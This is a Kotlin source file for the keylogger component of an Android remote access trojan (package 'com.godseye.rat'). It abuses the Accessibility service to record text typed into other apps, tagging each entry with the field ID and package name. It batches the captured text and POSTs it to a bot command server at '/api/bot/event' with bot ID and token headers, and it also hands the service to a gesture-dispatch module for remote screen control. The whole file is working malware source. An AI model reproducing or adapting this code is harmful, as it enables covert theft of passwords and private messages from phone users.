package com.godseye.rat

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityServiceInfo
import android.view.accessibility.AccessibilityEvent
import org.json.JSONObject
import java.io.OutputStream
import java.net.HttpURLConnection
import java.net.URL
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit

class KeylogService : AccessibilityService() {

    private val exec   = Executors.newSingleThreadScheduledExecutor()
    private val buffer = StringBuilder()
    private var lastPkg = ""
    private var lastField = ""

    override fun onServiceConnected() {
        // Make this instance available for ScreenInteract gesture dispatch
        ScreenInteract.svc = this

        val info = AccessibilityServiceInfo().apply {
            eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED or
                         AccessibilityEvent.TYPE_VIEW_FOCUSED or
                         AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED or
                         AccessibilityEvent.TYPE_VIEW_TEXT_SELECTION_CHANGED
            feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC
            flags = AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS or
                    AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS
            notificationTimeout = 100
        }
        serviceInfo = info

        // Flush buffer every 30 s
        exec.scheduleAtFixedRate({
            flush()
        }, 30, 30, TimeUnit.SECONDS)
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        event ?: return
        val pkg   = event.packageName?.toString() ?: ""
        val field = if (android.os.Build.VERSION.SDK_INT >= 18) event.viewIdResourceName ?: "" else ""

        when (event.eventType) {
            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> {
                if (pkg != lastPkg) {
                    if (buffer.isNotEmpty()) flush()
                    lastPkg   = pkg
                    lastField = ""
                }
            }
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                val text = event.text.joinToString("")
                if (field != lastField) {
                    buffer.append(" [${field.substringAfterLast('/')}] ")
                    lastField = field
                }
                buffer.append(text)
                if (buffer.length > 2048) flush()
            }
            else -> { /* window focus etc — ignore */ }
        }
    }

    override fun onInterrupt() { }

    override fun onDestroy() {
        ScreenInteract.svc = null
        exec.shutdown()
        flush()
        super.onDestroy()
    }

    private fun flush() {
        val text = synchronized(buffer) {
            val s = buffer.toString()
            buffer.clear()
            s
        }
        if (text.isBlank()) return

        Config.load(this)
        if (!Config.ready()) return

        val payload = JSONObject()
            .put("type",  "keylog")
            .put("pkg",   lastPkg)
            .put("text",  text)
            .put("ts",    System.currentTimeMillis())
            .put("bot",   Config.botId)
            .toString()

        Thread {
            try {
                val conn = URL("${Config.httpBase()}/api/bot/event").openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.connectTimeout = 8_000
                conn.readTimeout    = 8_000
                conn.setRequestProperty("Content-Type",  "application/json")
                conn.setRequestProperty("X-Bot-Id", Config.botId)
                conn.setRequestProperty("X-Token",  Config.tokenHash)
                val out: OutputStream = conn.outputStream
                out.write(payload.toByteArray(Charsets.UTF_8))
                out.flush()
                conn.responseCode
                conn.disconnect()
            } catch (_: Throwable) { }
        }.start()
    }
}
